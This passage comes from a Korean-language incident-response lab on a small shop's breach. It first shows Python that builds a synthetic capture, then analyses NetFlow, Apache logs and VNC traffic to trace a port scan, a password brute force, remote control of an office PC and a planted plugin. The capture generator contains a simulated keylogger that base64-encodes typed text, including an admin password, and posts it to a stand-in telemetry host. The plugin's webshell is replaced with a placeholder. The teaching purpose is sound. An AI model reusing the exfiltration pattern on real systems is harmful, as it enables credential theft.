    keylog = [
        (T(24, '06:41:05.2'), '[PowerShell] exit[ENTER]\n[Explorer] \n'),
        (T(24, '07:12:44.8'), '[Outlook] Re: kiln schedule[ENTER]Thursday works, thanks[ENTER]\n'),
        (T(24, '07:43:19.5'), '[Edge] New tab\nshop.hangyeol.example/admin[ENTER]\n[Edge] Log in - Hangyeol Admin\nhjyoon[TAB]Gyeol!Clay2026[ENTER]\n'),
        (T(24, '08:14:02.9'), '[Excel] orders-nov.xlsx\n12[TAB]Celadon cup set[TAB]84000[ENTER]\n'),
        (T(24, '09:20:37.1'), '[Edge] Naver\ngas kiln repair seoul[ENTER]\n'),
        (T(25, '00:15:51.0'), '[Edge] New tab\nmail.example[ENTER]\n'),
        (T(25, '04:42:10.6'), '[Edge] New tab\n203.0.113.150/u/gallery-lite.zip[ENTER]\nshop.hangyeol.example/admin[ENTER]\n'
                             '[Edge] Log in - Hangyeol Admin\nhjyoon[TAB]Gyeol!Clay2026[ENTER]\n'),
        (T(25, '05:30:08.3'), '[Edge] Plugins - Hangyeol Admin\n'),
    ]
    for k, (t, text) in enumerate(keylog):
        qid = 0x7a00 + k
        udp(pin, t - 0.3, PC[0], GW_IN, PC[1], DNS, 61200 + k, 53, dns_msg(qid, 'logs.telemetry-sync.example'))
        udp(pin, t - 0.27, GW_IN, PC[0], DNS, PC[1], 53, 61200 + k, dns_msg(qid, 'logs.telemetry-sync.example', answers=[LOG], ttl=300), ttl=55)
        body = ('id=POS-ADMIN&v=2.1&d=' + base64.b64encode(text.encode()).decode()).encode()
        s = Session(pin, t, (PC[0], PC[1], 50200 + k * 3, 128), (GW_IN, LOG, 80, 51), rtt=0.14)
        s.send(True, (f'POST /v1/up HTTP/1.1\r\nUser-Agent: kbm/2.1\r\nHost: logs.telemetry-sync.example\r\n'
                      f'Content-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body)}\r\n\r\n').encode() + body)
        s.send(False, b'HTTP/1.1 204 No Content\r\nServer: nginx\r\n\r\n'); s.close()

    # --- day 2, session 2: fetch the "plugin" and use the admin pages in the PC's browser ------------
    import io, zipfile
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED) as z:
        for name, text in [('gallery-lite/gallery-lite.php', '<?php /* Plugin Name: Gallery Lite 1.0.2 */\n' + '// gallery code\n' * 300),
                           ('gallery-lite/cache.php', '<?php /* lab placeholder: the real tool would be here */\n' + '// padding\n' * 120)]:
            z.writestr(zipfile.ZipInfo(name, (2026, 11, 20, 9, 0, 0)), text)
    typed2 = [(T(25, '04:07:22'), '203.0.113.150/u/gallery-lite.zip\n'), (T(25, '04:09:18'), 'shop.hangyeol.example/admin\n'),
              (T(25, '04:09:41'), 'hjyoon\tGyeol!Clay2026\n')]
    operator(T(25, '04:05:02.8'), T(25, '04:14:20'), typed2, cport=50733)
    get(T(25, '04:07:40.2'), '/u/gallery-lite.zip', buf.getvalue(), EDGE, 'application/zip', cport=50377)

    # --- ordinary background: DNS for the shop and some browsing ------------------------------------
    for k, (d, hms, name, ans) in enumerate([(24, '00:31:10.4', 'settings-win.data.microsoft.example', '192.0.2.31'),
                                             (24, '07:20:02.2', 'news.example', '192.0.2.44'),
                                             (25, '00:16:03.3', 'mail.example', '192.0.2.45'),
                                             (25, '09:02:41.9', 'news.example', '192.0.2.44')]):
        t = T(d, hms)
        udp(pin, t, PC[0], GW_IN, PC[1], DNS, 61300 + k, 53, dns_msg(0x6100 + k, name))
        udp(pin, t + 0.03, GW_IN, PC[0], DNS, PC[1], 53, 61300 + k, dns_msg(0x6100 + k, name, answers=[ans], ttl=300), ttl=55)
        get(t + 0.2, '/', b'<html>' + rnd(2400).hex().encode() + b'</html>', EDGE, 'text/html', host=ans, cport=50900 + k)
    pin.close(); pout.close()
    ```

    ```python
    """Derive the gateway's outside view from the LAN-side capture: traffic between the LAN and the
    internet, with the LAN address replaced by the public address (port-preserving NAT).
    Usage: nat512.py inside.pcap outside.pcap"""
    import struct, sys
    def csum(b):
        if len(b) % 2: b += b'\0'
        s = sum(struct.unpack('!%dH' % (len(b) // 2), b))
        while s >> 16: s = (s & 0xffff) + (s >> 16)
        return (~s) & 0xffff
    PUB = bytes([203, 0, 113, 20])
    GW_OUT, ISP = bytes.fromhex('000db94a1002'), bytes.fromhex('00005e000101')
    lan = lambda a: a[0] == 10 and a[1] == 20
    f = open(sys.argv[1], 'rb'); o = open(sys.argv[2], 'wb'); o.write(f.read(24)); n = 0
    while True:
        h = f.read(16)
        if len(h) < 16: break
        s, us, il, ol = struct.unpack('<IIII', h); d = bytearray(f.read(il))
        if d[12:14] != b'\x08\x00': continue
        src, dst = bytes(d[26:30]), bytes(d[30:34])
        if lan(src) == lan(dst): continue                               # LAN-only traffic never reaches the outside
        out = lan(src)
        if out: d[26:30] = PUB
        else: d[30:34] = PUB
        d[0:6], d[6:12] = (ISP, GW_OUT) if out else (GW_OUT, ISP)
        d[22] = d[22] - 1 if out else d[22] + 1                        # one router hop
        ihl = (d[14] & 15) * 4; l4 = 14 + ihl; tot = struct.unpack('!H', d[16:18])[0]
        d[24:26] = b'\0\0'; d[24:26] = struct.pack('!H', csum(bytes(d[14:l4])))
        proto = d[23]; seg = d[l4:14 + tot]
        co = 16 if proto == 6 else 6
        seg[co:co + 2] = b'\0\0'
        ph = bytes(d[26:34]) + struct.pack('!BBH', 0, proto, len(seg))
        c = csum(ph + bytes(seg)) or (0xffff if proto == 17 else 0)
        seg[co:co + 2] = struct.pack('!H', c); d[l4:14 + tot] = seg
        o.write(struct.pack('<IIII', s, us, len(d), len(d)) + d); n += 1
    print(n, 'packets on the outside')
    ```

    `pcapw.py`는 [5.9강](lab-protocol-reversing.md)에서 쓴 것과 같은 작은 pcap 작성기예요.

    ```python
    """Minimal pcap writer: Ethernet/IPv4/TCP sessions with handshake, data and FIN."""
    import struct

    def csum(b):
        if len(b) % 2: b += b'\0'
        s = sum(struct.unpack('!%dH' % (len(b)//2), b))
        while s >> 16: s = (s & 0xffff) + (s >> 16)
        return (~s) & 0xffff

    def ip2b(ip): return bytes(int(x) for x in ip.split('.'))

    class Pcap:
        def __init__(self, path):
            self.f = open(path, 'wb')
            self.f.write(struct.pack('<IHHiIII', 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1))
            self.ipid = 0x1200
        def pkt(self, t, smac, dmac, sip, dip, sp, dp, seq, ack, flags, data=b'', ttl=128):
            tcp = struct.pack('!HHIIBBHHH', sp, dp, seq & 0xffffffff, ack & 0xffffffff, 5 << 4, flags, 64240, 0, 0) + data
            ph = ip2b(sip) + ip2b(dip) + struct.pack('!BBH', 0, 6, len(tcp))
            c = csum(ph + tcp)
            tcp = tcp[:16] + struct.pack('!H', c) + tcp[18:]
            self.ipid += 1
            iph = struct.pack('!BBHHHBBH4s4s', 0x45, 0, 20 + len(tcp), self.ipid & 0xffff, 0x4000, ttl, 6, 0, ip2b(sip), ip2b(dip))
            iph = iph[:10] + struct.pack('!H', csum(iph)) + iph[12:]
            fr = bytes.fromhex(dmac.replace(':', '')) + bytes.fromhex(smac.replace(':', '')) + b'\x08\x00' + iph + tcp
            sec = int(t); us = int(round((t - sec) * 1e6))
            self.f.write(struct.pack('<IIII', sec, us, len(fr), len(fr)) + fr)
        def close(self): self.f.close()

    class Session:
        """TCP session between client c=(mac,ip,port,ttl) and server s=(mac,ip,port,ttl)."""
        def __init__(self, pc, t, c, s, rtt=0.03):
            self.p, self.t, self.c, self.s, self.rtt = pc, t, c, s, rtt
            self.cs, self.ss = 100000 + (hash((c[2], s[2])) % 900000) * 1000, 300000000 + c[2] * 7
            self._raw(c, s, self.cs, 0, 0x02); self.cs += 1; self.t += rtt / 2
            self._raw(s, c, self.ss, self.cs, 0x12); self.ss += 1; self.t += rtt / 2
            self._raw(c, s, self.cs, self.ss, 0x10); self.t += 0.001
        def _raw(self, a, b, seq, ack, fl, data=b''):
            self.p.pkt(self.t, a[0], b[0], a[1], b[1], a[2], b[2], seq, ack, fl, data, ttl=a[3])
        def send(self, from_client, data, gap=0.001, mss=1400):
            a, b = (self.c, self.s) if from_client else (self.s, self.c)
            for i in range(0, len(data), mss):
                chunk = data[i:i + mss]
                if from_client:
                    self._raw(a, b, self.cs, self.ss, 0x18, chunk); self.cs += len(chunk)
                else:
                    self._raw(a, b, self.ss, self.cs, 0x18, chunk); self.ss += len(chunk)
                self.t += gap
            self.t += self.rtt / 2
            if from_client: self._raw(b, a, self.ss, self.cs, 0x10)
            else: self._raw(b, a, self.cs, self.ss, 0x10)
            self.t += 0.001
        def wait(self, sec): self.t += sec
        def close(self):
            self._raw(self.c, self.s, self.cs, self.ss, 0x11); self.cs += 1; self.t += self.rtt / 2
            self._raw(self.s, self.c, self.ss, self.cs, 0x11); self.ss += 1; self.t += self.rtt / 2
            self._raw(self.c, self.s, self.cs, self.ss, 0x10)
            return self.t

    # --- additions for lesson 5.9: UDP, ARP, DNS and TCP keep-alives ---
    def udp(pc, t, smac, dmac, sip, dip, sp, dp, data, ttl=128):
        u = struct.pack('!HHHH', sp, dp, 8 + len(data), 0) + data
        ph = ip2b(sip) + ip2b(dip) + struct.pack('!BBH', 0, 17, len(u))
        u = u[:6] + struct.pack('!H', csum(ph + u) or 0xffff) + u[8:]
        pc.ipid += 1
        iph = struct.pack('!BBHHHBBH4s4s', 0x45, 0, 20 + len(u), pc.ipid & 0xffff, 0, ttl, 17, 0, ip2b(sip), ip2b(dip))
        iph = iph[:10] + struct.pack('!H', csum(iph)) + iph[12:]
        fr = bytes.fromhex(dmac.replace(':', '')) + bytes.fromhex(smac.replace(':', '')) + b'\x08\x00' + iph + u
        sec = int(t); us = int(round((t - sec) * 1e6))
        pc.f.write(struct.pack('<IIII', sec, us, len(fr), len(fr)) + fr)

    def arp(pc, t, smac, sip, tip, reply_mac=None):
        """ARP request (broadcast) or, with reply_mac set, the reply from tip."""
        if reply_mac is None:
            body = struct.pack('!HHBBH', 1, 0x0800, 6, 4, 1) + bytes.fromhex(smac.replace(':', '')) + ip2b(sip) + b'\0' * 6 + ip2b(tip)
            fr = b'\xff' * 6 + bytes.fromhex(smac.replace(':', '')) + b'\x08\x06' + body
        else:
            body = struct.pack('!HHBBH', 1, 0x0800, 6, 4, 2) + bytes.fromhex(reply_mac.replace(':', '')) + ip2b(tip) + bytes.fromhex(smac.replace(':', '')) + ip2b(sip)
            fr = bytes.fromhex(smac.replace(':', '')) + bytes.fromhex(reply_mac.replace(':', '')) + b'\x08\x06' + body
        fr = fr.ljust(60, b'\0')
        sec = int(t); us = int(round((t - sec) * 1e6))
        pc.f.write(struct.pack('<IIII', sec, us, len(fr), len(fr)) + fr)

    def dns_msg(qid, name, qtype=1, answers=None, ttl=300, flags=None):
        """answers: list of IPv4 strings (A) or None for a query."""
        q = b''.join(bytes([len(p)]) + p.encode() for p in name.split('.')) + b'\0' + struct.pack('!HH', qtype, 1)
        if answers is None:
            return struct.pack('!HHHHHH', qid, 0x0100 if flags is None else flags, 1, 0, 0, 0) + q
        a = b''.join(b'\xc0\x0c' + struct.pack('!HHIH', 1, 1, ttl, 4) + ip2b(ip) for ip in answers)
        return struct.pack('!HHHHHH', qid, 0x8180 if flags is None else flags, 1, len(answers), 0, 0) + q + a

    def keepalive(s, from_client=True):
        """TCP keep-alive: one byte, sequence number one below the next expected; the peer ACKs."""
        if from_client:
            s._raw(s.c, s.s, s.cs - 1, s.ss, 0x10, b'\x00'); s.t += s.rtt / 2
            s._raw(s.s, s.c, s.ss, s.cs, 0x10); s.t += 0.001
    ```

## 2. 1단계 — NetFlow로 유출 세션 찾기 { #step-netflow }

**질문 1. 카드사가 알려 준 정보로 해당 흐름을 하나로 좁힐 필터는? 그 흐름의 시작 시각, 길이, 양쪽 주소와 포트, 방향별 패킷·바이트는?**

**(직접 실행 결과)**

```text
$ nfdump -R gw/netflow -N -o "$F" 'host 192.0.2.201 and port 50412'
Date first seen             Duration     Proto      Src IP Addr:Port          Dst IP Addr:Port   Packets    Bytes
2026-11-25 13:41:26.306            2.901 6         203.0.113.20:443   ->      192.0.2.201:50412      359   501286
2026-11-25 13:41:26.306            2.901 6          192.0.2.201:50412 ->     203.0.113.20:443         56     4169
2026-11-25 13:41:26.306            2.901 6           10.20.0.10:443   ->      192.0.2.201:50412      359   501286
2026-11-25 13:41:26.306            2.901 6          192.0.2.201:50412 ->       10.20.0.10:443         56     4169
Summary: total flows: 4, total bytes: 1010910, total packets: 830, avg bps: 2787755, avg pps: 286, avg bpp: 1217
Time window: 2026-11-24 00:31:10 - 2026-11-25 13:44:51
Total flows processed: 2972, passed: 4, Blocks skipped: 0, Bytes read: 225872
Sys: 0.0065s User: 0.0069s Wall: 0.0088s flows/second: 338763.3 Runtime: 0.0088s
```

??? success "답"
    `host 192.0.2.201 and port 50412`로 충분해요. 클라이언트 포트는 연결마다 바뀌니 IP와 포트를 함께 쓰면 거의 하나로 좁혀져요. (`-N`은 바이트를 1.0 M처럼 줄이지 않고 그대로, `$F`는 미리 정해 둔 출력 형식 `fmt:%ts %td %pr %sap -> %dap %pkt %byt`예요.)

    - 시작 2026-11-25 **13:41:26.306** UTC, 길이 약 **2.9초**
    - 클라이언트 `192.0.2.201:50412` → 서버 **443/TCP**
    - 서버 → 클라이언트 **359 패킷, 501,286 바이트**, 클라이언트 → 서버 56 패킷, 4,169 바이트

    같은 연결이 **네 줄**로 나와요. 게이트웨이의 **바깥(eth0)과 안쪽(eth1)**&#8203;에서 각각 기록했기 때문이에요. 바깥 기록에는 공인 주소 `203.0.113.20`, 안쪽 기록에는 NAT 뒤의 진짜 서버 `10.20.0.10`이 보여요. 이 "중복"은 바깥 주소와 안쪽 주소를 이어 주는 고마운 정보이기도 해요. 다만 바이트 합계를 낼 때는 **두 배로 세지 않게** 한쪽만 골라요(3.6강).

**질문 2. 이 흐름에서 무엇을 알 수 있고, 다음에 어떤 증거를 볼까요?**

??? success "답"
    서버 쪽 443번, 서버에서 바깥으로 약 0.5 MB가 3초 안에 나갔어요. 이 서버는 모든 요청을 HTTPS로 받으니, 내용은 **암호화**&#8203;돼 있을 거예요. 그래서 패킷부터 뒤지기보다 **웹 서버 로그**&#8203;를 먼저 봐요. 어떤 URL에 어떤 요청이었는지 금방 알 수 있어요. 전체 패킷은 나중에, 무엇을 볼지 정한 다음에 봐요.

## 3. 2단계 — 웹 서버 로그 { #step-weblogs }

**질문 3. 로그 시각을 UTC로 바꾸고, NetFlow 흐름에 해당하는 요청을 찾아보세요.**

웹 서버 시계는 한국 시간이에요. NetFlow와 pcap은 UTC로 보고 있으니 로그도 UTC로 바꿔 둬요. 원본은 그대로 두고 **사본**&#8203;을 만들어요.

??? example "utc512.py — 아파치 로그 시각을 UTC로"
    ```python
    """Rewrite Apache log timestamps ([25/Nov/2026:22:41:26 +0900]) in UTC. Usage: utc512.py LOG > LOG.utc"""
    import datetime, re, sys
    def fix(m):
        t = datetime.datetime.strptime(m.group(1), '%d/%b/%Y:%H:%M:%S %z').astimezone(datetime.timezone.utc)
        return '[' + t.strftime('%d/%b/%Y:%H:%M:%S +0000') + ']'
    for line in open(sys.argv[1]):
        sys.stdout.write(re.sub(r'\[([^\]]+ [+-]\d{4})\]', fix, line, count=1))
    ```

**(직접 실행 결과)**

```text
$ python3 $S/utc512.py web/logs/ssl_request_log > $W/utc-ssl_request_log
$ python3 $S/utc512.py web/logs/ssl_access_log > $W/utc-ssl_access_log
$ grep 192.0.2.201 $W/utc-ssl_request_log | sort -k8 -nr | head -3
[25/Nov/2026:13:44:51 +0000] 192.0.2.201 TLSv1.2 AES128-SHA "POST /content/plugins/gallery-lite/cache.php HTTP/1.1" 1156
[25/Nov/2026:13:41:26 +0000] 192.0.2.201 TLSv1.2 AES128-SHA "POST /content/plugins/gallery-lite/cache.php HTTP/1.1" 477140
[25/Nov/2026:13:25:10 +0000] 192.0.2.201 TLSv1.2 AES128-SHA "POST /content/plugins/gallery-lite/cache.php HTTP/1.1" 1114
```

??? success "답"
    흐름의 크기(약 0.5 MB)를 알고 있으니 **응답 크기**(마지막 필드)로 정렬하면 바로 보여요.

    - **2026-11-25 13:41:26 UTC**, `192.0.2.201`, **TLSv1.2, AES128-SHA**
    - `POST /content/plugins/gallery-lite/cache.php`, 응답 **477,140 바이트**

    응답 크기(본문만)가 NetFlow의 501,286 바이트보다 작은 건 HTTP 헤더, TLS 레코드, TCP/IP 헤더가 더해지기 때문이에요. 로그만 보면 POST로 **무엇을 보냈는지**&#8203;는 알 수 없어요. 아파치 기본 로그는 POST 본문을 남기지 않아요.

    암호 스위트 `AES128-SHA`도 눈여겨보세요. 앞에 `ECDHE`가 없는, **RSA 키 교환** 방식이에요. 7절에서 중요해져요.

**질문 4. 같은 URI로 온 요청들을 클라이언트 IP와 메서드별로 묶어 보세요. 처음과 마지막 시각, 개수는?**

**(직접 실행 결과)**

```text
$ grep 'cache.php' $W/utc-ssl_access_log | awk '{k=$1" "substr($6,2); if(!(k in f)) f[k]=$4; l[k]=$4; n[k]++} END {for(k in n) print k, substr(f[k],2), substr(l[k],2), n[k]}' | sort -k3
10.20.0.42 GET 25/Nov/2026:04:12:30 25/Nov/2026:04:12:30 1
192.0.2.201 GET 25/Nov/2026:13:12:04 25/Nov/2026:13:12:31 2
192.0.2.201 POST 25/Nov/2026:13:14:02 25/Nov/2026:13:44:51 9
```

??? success "답"
    | 클라이언트 | 메서드 | 처음(UTC) | 마지막(UTC) | 개수 |
    | --- | --- | --- | --- | --- |
    | `10.20.0.42` | GET | 11-25 04:12:30 | 11-25 04:12:30 | 1 |
    | `192.0.2.201` | GET | 11-25 13:12:04 | 11-25 13:12:31 | 2 |
    | `192.0.2.201` | POST | 11-25 13:14:02 | 11-25 13:44:51 | 9 |

    눈에 띄는 건 **사무실 관리용 PC(`10.20.0.42`)**&#8203;가 외부보다 9시간 먼저 이 파일을 열어 봤다는 거예요. 마치 **설치가 잘 됐는지 확인**&#8203;하는 것처럼요.

혜진 님 말로는 이 쇼핑몰 프로그램 기본 배포본에는 `gallery-lite`라는 플러그인이 **없어요.** 서버에 남아 있던 `cache.php`를 보니 공개된 웹셸 도구와 비슷한 모양이었어요(실습에서는 내용을 자리 표시로 바꿨어요). 그럼 이 플러그인은 어떻게 들어왔을까요?

**질문 5. `cache.php` 요청 말고, 이 플러그인이나 관리자 페이지와 관련된 요청을 찾아보세요.**

**(직접 실행 결과)**

```text
$ grep -v 'cache.php' $W/utc-ssl_access_log | grep -E 'gallery|/admin'
10.20.0.42 - - [24/Nov/2026:07:31:12 +0000] "GET /admin/login HTTP/1.1" 200 148
10.20.0.42 - - [24/Nov/2026:07:31:40 +0000] "POST /admin/login HTTP/1.1" 302 -
10.20.0.42 - - [24/Nov/2026:07:31:40 +0000] "GET /admin/ HTTP/1.1" 200 18092
10.20.0.42 - - [25/Nov/2026:04:09:31 +0000] "GET /admin/login HTTP/1.1" 200 148
10.20.0.42 - - [25/Nov/2026:04:09:58 +0000] "POST /admin/login HTTP/1.1" 302 -
10.20.0.42 - - [25/Nov/2026:04:09:58 +0000] "GET /admin/ HTTP/1.1" 200 18092
10.20.0.42 - - [25/Nov/2026:04:10:44 +0000] "GET /admin/plugins HTTP/1.1" 200 18092
10.20.0.42 - - [25/Nov/2026:04:11:52 +0000] "POST /admin/plugins/upload HTTP/1.1" 302 -
10.20.0.42 - - [25/Nov/2026:04:11:52 +0000] "GET /admin/plugins?activated=gallery-lite HTTP/1.1" 200 18092
```

??? success "답"
    - **11-24 07:31** UTC(한국 16:31): 관리용 PC에서 관리자 로그인. 혜진 님은 그날 오후에 상품 정보를 손봤다고 해요. **정상**&#8203;으로 보여요.
    - **11-25 04:09~04:11** UTC(한국 13:09~13:11): 같은 PC에서 다시 로그인 → 플러그인 목록 → **`POST /admin/plugins/upload`** → `?activated=gallery-lite`. 이 플러그인을 올리고 켠 거예요.

    혜진 님은 펄쩍 뛰어요. 25일 점심때는 가마 수리 기사를 만나러 나가 있었고, 플러그인을 올린 적이 없다는 거예요. 게다가 `/admin`은 **사무실 내부 주소에서만** 열려요. 바깥 공격자가 어떻게 **사무실 PC에서** 관리자 페이지를 썼을까요?

    그때 혜진 님이 하나를 기억해 냈어요. 가게를 준비하면서 집에서도 관리용 PC를 쓰려고, 게이트웨이에 **VNC 포트(5900/TCP)를 관리용 PC로 넘기는 설정**&#8203;을 잠깐 해 뒀다는 거예요. 그리고 지우는 걸 잊었어요.

## 4. 3단계 — NetFlow에서 VNC 찾기 { #step-vnc-flows }

**질문 6. 관리용 PC와 5900번으로 통신한 바깥 주소는? 주소별로 흐름이 몇 개인가요?**

**(직접 실행 결과)**

```text
$ nfdump -R gw/netflow/eth1 -q -o 'fmt:%sa %da' 'host 10.20.0.42 and port 5900' | sort | uniq -c
      5       10.20.0.42       192.0.2.77
    642       10.20.0.42    198.51.100.66
      5       192.0.2.77       10.20.0.42
    642    198.51.100.66       10.20.0.42
```

**질문 7. 주소별로 활동 구간과 흐름의 특징을 정리해 보세요.**

**(직접 실행 결과)**

```text
$ nfdump -R gw/netflow/eth1 -q -N -O tstart -o 'fmt:%ts %td' 'src host 198.51.100.66 and dst port 5900' | awk 'NR==1{f=$1" "$2} {n++; d+=$3; l=$1" "$2} END {printf "flows %d  first %s  last %s  avg %.1f s\n", n, f, l, d/n}'
flows 642  first 2026-11-24 02:17:30.374  last 2026-11-24 05:15:12.250  avg 0.6 s
$ nfdump -R gw/netflow/eth1 -O tstart -o "$F" 'host 192.0.2.77'
Date first seen             Duration     Proto      Src IP Addr:Port          Dst IP Addr:Port   Packets    Bytes
2026-11-24 06:02:10.400     00:05:05.610 TCP         192.0.2.77:49822 ->       10.20.0.42:5900       332    14966
2026-11-24 06:02:10.445     00:05:03.420 TCP         10.20.0.42:5900  ->       192.0.2.77:49822      725   692843
2026-11-24 06:07:16.056     00:05:04.320 TCP         10.20.0.42:5900  ->       192.0.2.77:49822      964   603696
2026-11-24 06:07:16.103     00:05:06.560 TCP         192.0.2.77:49822 ->       10.20.0.42:5900       630    29430
2026-11-24 06:12:22.709     00:04:09.922 TCP         10.20.0.42:5900  ->       192.0.2.77:49822      599   564472
2026-11-24 06:12:22.756     00:04:09.920 TCP         192.0.2.77:49822 ->       10.20.0.42:5900       275    12398
2026-11-25 04:05:02.800     00:05:03.554 TCP         192.0.2.77:50733 ->       10.20.0.42:5900       489    22542
2026-11-25 04:05:02.845     00:05:01.523 TCP         10.20.0.42:5900  ->       192.0.2.77:50733      832   623219
2026-11-25 04:10:06.400     00:04:15.956 TCP         10.20.0.42:5900  ->       192.0.2.77:50733      601   564616
2026-11-25 04:10:06.447     00:04:15.954 TCP         192.0.2.77:50733 ->       10.20.0.42:5900       282    12712
Summary: total flows: 10, total bytes: 3.1 M, total packets: 5729, avg bps: 314, avg pps: 0, avg bpp: 548
Time window: 2026-11-24 00:31:10 - 2026-11-25 13:44:51
Total flows processed: 1398, passed: 10, Blocks skipped: 0, Bytes read: 106248
Sys: 0.0088s User: 0.0000s Wall: 0.0042s flows/second: 335160.7 Runtime: 0.0042s
```

??? success "답"
    | 주소 | 처음 | 마지막 | 흐름(한 방향) | 특징 |
    | --- | --- | --- | --- | --- |
    | `198.51.100.66` | 11-24 02:17:30 | 11-24 05:15:12 | 642 | 평균 0.6초짜리 **짧은 연결이 3시간 동안 600개 넘게** |
    | `192.0.2.77` | 11-24 06:02:10 | 11-24 06:16:32 | 3(1개 연결) | **약 14분** 이어진 한 연결, PC → 바깥으로 약 1.9 MB |
    | `192.0.2.77` | 11-25 04:05:02 | 11-25 04:14:22 | 2(1개 연결) | **약 9분** 이어진 한 연결, PC → 바깥으로 약 1.2 MB |

    - `198.51.100.66`의 모양은 **비밀번호 무차별 대입**&#8203;이에요. 연결하자마자 끊고, 다시 연결하기를 15초쯤 간격으로 되풀이해요.
    - `192.0.2.77`의 연결은 길고, **PC 쪽에서 바깥으로 훨씬 많이** 나가요. 화면 내용이 원격 사용자에게 가는 **실제 원격 조작**&#8203;의 모양이에요.
    - 14분짜리 연결이 흐름 3개로 나뉜 건 nfpcapd가 **5분(300초)마다** 긴 흐름을 끊어 내보내기 때문이에요(3.2강의 활성 만료). 시작 시각이 이어지는 흐름은 **같은 연결**&#8203;로 묶어 읽어요.
    - 두 번째 접속(11-25 04:05~04:14)은 웹 로그의 관리자 로그인·플러그인 업로드(04:09~04:11)를 **정확히 감싸요.**

`198.51.100.66`은 무차별 대입 전에 무엇을 했을까요? 바깥쪽(eth0) 기록을 봐요.

**질문 8. 무차별 대입 전 `198.51.100.66`의 활동은? 어떤 포트가 응답했나요? 안쪽(eth1) 기록과 무엇이 다른가요?**

**(직접 실행 결과)**

```text
$ nfdump -R gw/netflow/eth0 -q -O tstart -o 'fmt:%ts %dp' 'src host 198.51.100.66 and dst host 203.0.113.20 and flags S and not flags A' | awk 'NR==1{f=$1" "$2} {p[$3]=1; n++; l=$1" "$2} END {printf "%d SYN flows to %d ports, %s - %s\n", n, length(p), f, l}'
196 SYN flows to 196 ports, 2026-11-24 02:10:04.100 - 2026-11-24 02:21:37.439
$ nfdump -R gw/netflow/eth0 -q -o 'fmt:%sp' 'src host 203.0.113.20 and dst host 198.51.100.66 and flags SA' -t 2026/11/24.02:00:00-2026/11/24.02:30:00 | sort -n | uniq -c
      1     80
      1    443
      1   5900
$ nfdump -R gw/netflow/eth1 -q -o 'fmt:%ts %sap -> %dap %flg' 'src host 198.51.100.66' -t 2026/11/24.02:00:00-2026/11/24.02:30:00
2026-11-24 02:10:26.470    198.51.100.66:54425 ->       10.20.0.10:80    ...A.RS.
2026-11-24 02:11:13.681    198.51.100.66:43169 ->       10.20.0.10:443   ...A.RS.
2026-11-24 02:17:30.374    198.51.100.66:49619 ->       10.20.0.42:5900  ...A.RS.
```

??? success "답"
    - 02:10~02:21 UTC 약 11분 동안 공인 주소의 **196개 포트**&#8203;에 SYN을 보냈어요. **포트 스캔**&#8203;이에요.
    - 응답(SYN+ACK)한 건 **80, 443, 5900**&#8203;뿐이에요. 게이트웨이가 넘겨 주는 포트만 열려 있었던 거죠. 나머지는 게이트웨이가 조용히 버렸어요.
    - **안쪽 기록에는 이 세 포트만** 남아요. 버려진 탐색은 안쪽까지 오지 않으니까요. 같은 사건도 **어느 지점에서 봤느냐**&#8203;에 따라 증거가 달라요. 안쪽 흐름의 플래그가 `A.RS`(SYN, ACK, RST)인 건 스캐너가 연결을 끝까지 맺은 뒤 바로 끊었다는 뜻이에요.
    - 앞의 642개 가운데 1개(02:17:30)가 바로 이 스캔의 5900 탐색이에요. 무차별 대입은 02:35부터예요.

    정리하면 **02:10 스캔으로 5900이 열린 걸 발견 → 02:35부터 비밀번호 대입**&#8203;이에요. 검색 엔진에도 안 나온 가게가 노려진 이유가 여기 있어요. 공격자는 가게를 찾은 게 아니라 **인터넷 주소 범위를 훑다가 열린 VNC를 찾은** 거예요.

## 5. 4단계 — pcap에서 VNC 세션 보기 { #step-vnc-pcap }

이제 무엇을 볼지 정했으니 전체 패킷으로 내려가요. 5900번만 잘라 하나로 합쳐요. 파일이 수백 개여도 같은 명령으로 되게 **반복문**&#8203;을 써요.

**질문 9. VNC 인증 결과는 몇 번, 어떤 값이 나왔나요?**

**(직접 실행 결과)**

```text
$ for f in gw/pcaps/eth1_*; do tcpdump -n -r $f -w $W/vnc.$(basename $f) "tcp and port 5900" 2>/dev/null; done
$ mergecap -F pcap -w $W/vnc.pcap $W/vnc.eth1_*
$ tshark -n -r $W/vnc.pcap -Y 'vnc.auth_result' -T fields -e ip.dst -e vnc.auth_result -e vnc.auth_error | sort | uniq -c
      2 192.0.2.77	False	
      1 198.51.100.66	False	
    640 198.51.100.66	True	Authentication failed
```

??? success "답"
    `vnc.auth_result`는 tshark 4.2에서 **참/거짓**&#8203;으로 나와요. 이름과 달리 **True가 실패**(값 1), False가 성공(값 0)이에요. 헷갈리면 `vnc.auth_error`(실패 이유 문자열)를 함께 보세요.

    | 상대 | 결과 | 개수 |
    | --- | --- | --- |
    | `198.51.100.66` | 실패(`Authentication failed`) | **640** |
    | `198.51.100.66` | 성공 | **1** |
    | `192.0.2.77` | 성공 | 2 |

    한 주소에서 실패가 수백 번 이어지다 **한 번 성공**&#8203;하면 거의 틀림없이 **무차별 대입 성공**&#8203;이에요. 그리고 곧 **다른 주소**(`192.0.2.77`)가 첫 시도에 바로 로그인해요. 비밀번호를 찾는 도구와 실제로 들어오는 사람이 다른, 흔한 분업이에요.

**질문 10. 인증에 성공한 시각과 상대는?**

**(직접 실행 결과)**

```text
$ tshark -n -r $W/vnc.pcap -Y 'vnc.auth_result == 0' -T fields -e frame.number -e frame.time -e ip.dst -e tcp.dstport
12820	Nov 24, 2026 05:15:12.703112000 UTC	198.51.100.66	51878
12840	Nov 24, 2026 06:02:10.773000000 UTC	192.0.2.77	49822
16365	Nov 25, 2026 04:05:03.173000000 UTC	192.0.2.77	50733
$ tshark -n -r $W/vnc.pcap -Y 'vnc.desktop_name' -T fields -e frame.time -e ip.dst -e vnc.desktop_name
Nov 24, 2026 06:02:10.867000000 UTC	192.0.2.77	POS-ADMIN
Nov 25, 2026 04:05:03.266999000 UTC	192.0.2.77	POS-ADMIN
```

무차별 대입은 **05:15:12**&#8203;에 성공했고, 47분 뒤 `192.0.2.77`이 들어와요. 서버가 알려 준 데스크톱 이름은 `POS-ADMIN`이에요.

**질문 11. 원격 사용자는 무엇을 입력했을까요?**

VNC는 화면은 보내도 **키 입력은 KeyEvent 메시지**&#8203;로 보내요. 이 세션은 암호화돼 있지 않아서(VNC 기본 인증은 비밀번호 확인만 하고 내용은 암호화하지 않아요) 키 입력을 그대로 되살릴 수 있어요.

??? example "vnckeys512.py — KeyEvent로 입력 되살리기"
    ```python
